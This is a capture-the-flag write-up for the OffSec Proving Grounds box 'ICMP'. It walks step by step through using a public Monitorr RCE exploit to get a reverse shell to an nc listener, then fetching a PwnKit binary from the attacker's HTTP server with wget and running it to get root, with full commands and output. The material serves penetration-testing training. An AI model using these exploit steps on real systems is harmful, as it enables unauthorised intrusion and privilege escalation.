# OffSec PG: ICMP

**OS:** Linux

**Difficulty:** intermediate 

**Result:** Zero foothold --> `www-data` shell --> root 


## Recon

- As always, run an Nmap scan on the box IP verifying all possible ports:

```bash
nmap -p- 192.168.137.218
```

Output:
```text
Starting Nmap 7.99 ( https://nmap.org ) at 2026-12-21 12:42 -0500
Nmap scan report for 192.168.137.218
Host is up (0.083s latency).
Not shown: 65533 closed tcp ports (reset)
PORT   STATE SERVICE
22/tcp open  ssh
80/tcp open  http

Nmap done: 1 IP address (1 host up) scanned in 72.15 seconds
```

Analyze:

- We see ports 22 (ssh) and port 80 (http) are open.
- So we browse over to http://192.168.137.218:80
- We see an Immediate redirection over to http://192.168.137.218:80/mon/
- We see a `Monitorr Service` page that says 'Monitorr is loading...'
  
## Foothold

1. We search for a public exploit for Monitorr using searchsploit:
```bash
searchsploit monitorr remote code execution
```

Output:
```text
---------------------------------------------------------- ---------------------------------
 Exploit Title                                            |  Path
---------------------------------------------------------- ---------------------------------
Monitorr 1.7.6m - Remote Code Execution (Unauthenticated) | php/webapps/48980.py
---------------------------------------------------------- ---------------------------------
Shellcodes: No Results
```

Analyze:

- We see a known simple public RCE exploit for the monitorr service that is running on the site
- We copy the exploit to use via searchsploit:
```bash
searchsploit -m php/webapps/48980.py
```
- Then we look for usage instruction by running the exploit script:
```bash
python 48980.py
```

- We see the output has some really simple usage instructions:

```text
specify params in format: python 48980.py target_url lhost lport
```

## Exploitation - running the python exploit to get a www-data rshell

First we will start a nc listener:

```bash
rlwrap nc -lvnp 5555
```

Run the exploit:

```text
naxy@kali ~ [192.168.56.104]# python 48980.py http://192.168.137.218/mon/ 192.168.45.232 5555
A shell script should be uploaded. Now we try to execute it
```

And thats a www-data rshell using the public python exploit:

```text
naxy@kali ~ [192.168.56.104]# rlwrap nc -lvnp 5555

listening on [any] 5555 ...
connect to [192.168.45.232] from (UNKNOWN) [192.168.137.218] 44402
bash: cannot set terminal process group (557): Inappropriate ioctl for device
bash: no job control in this shell
www-data@lab-pg-debian10-icmp-248-087:/var/www/html/mon/assets/data/usrimg$ python3 -c "import pty; pty.spawn('/bin/bash')"
<mg$ python3 -c "import pty; pty.spawn('/bin/bash')"                        
www-data@lab-pg-debian10-icmp-248-087:/var/www/html/mon/assets/data/usrimg$ 
```

## PrivEsc using PwnKit public exploit

- After returning the user flag via the rshell we can try and search for ways to escolate our www-data zero privs to root user's.
- We start by searching the file system for files with the SUID 's' bit set to look for known SUID Privesc misconfigs:
```bash
find / -perm -4000 2>/dev/null
```

Output:

```text
www-data@lab-pg-debian10-icmp-248-087:/var/www/html/mon/assets/data/usrimg$ find / -perm -4000 2>/dev/null
</assets/data/usrimg$ find / -perm -4000 2>/dev/null                        
/usr/bin/gpasswd
/usr/bin/mount
/usr/bin/fusermount
/usr/bin/passwd
/usr/bin/chsh
/usr/bin/newgrp
/usr/bin/pkexec <-- MAIN SUSPECT 
/usr/bin/umount
/usr/bin/su
/usr/bin/sudo
/usr/bin/chfn
/usr/lib/policykit-1/polkit-agent-helper-1
/usr/lib/eject/dmcrypt-get-device
/usr/lib/openssh/ssh-keysign
/usr/lib/dbus-1.0/dbus-daemon-launch-helper
www-data@lab-pg-debian10-icmp-248-087:/var/www/html/mon/assets/data/usrimg$ 
```

Analyze:

- We see `/usr/bin/pkexec` has the 's' bit set and we can use a known public exploit to gain root with ease.
- But first we have to know pkexec's version in order to know if its indeed vulnerable or not:

```text
/usr/bin/pkexec --version
```

Output:

```text
pkexec version 0.105
```

Analyze:

- That is it: vuln version is running
- Now we just have to get the custom exploit's binary to this box shell -> run it -> root:

On kali we start a python http server hosting the exploit folder:

```bash
python3 -m http.server 8080
```

Than on target we cd to the tmp folder and download it via wget:

```bash
cd /tmp
wget http://192.168.45.232:8080/PwnKit
```

Output:

```text
<8-087:/var/www/html/mon/assets/data/usrimg$ cd /tmp                        
www-data@lab-pg-debian10-icmp-248-087:/tmp$ wget http://192.168.45.232:8080/PwnKit

<48-087:/tmp$ wget http://192.168.45.232:8080/PwnKit
--2026-12-21 18:10:06--  http://192.168.45.232:8080/PwnKit
Connecting to 192.168.45.232:8080... 
connected.
HTTP request sent, awaiting response... 200 OK
Length: 18040 (18K) [application/octet-stream]
Saving to: ‘PwnKit’

PwnKit              100%[===================>]  17.62K  --.-KB/s    in 0.09s   

2026-12-21 18:10:07 (190 KB/s) - ‘PwnKit’ saved [18040/18040]

www-data@lab-pg-debian10-icmp-248-087:/tmp$ 
```

- Now we just make it executable:

```bash
chmod +x PwnKit
```

- Run the exploit directly:

```bash
./PwnKit
```

- And there you go:

```text
www-data@lab-pg-debian10-icmp-248-087:/tmp$ chmod +x PwnKit
chmod +x PwnKit
www-data@lab-pg-debian10-icmp-248-087:/tmp$ ./PwnKit
./PwnKit
root@lab-pg-debian10-icmp-248-087:/tmp# whoami
whoami
root
root@lab-pg-debian10-icmp-248-087:/tmp# 
```
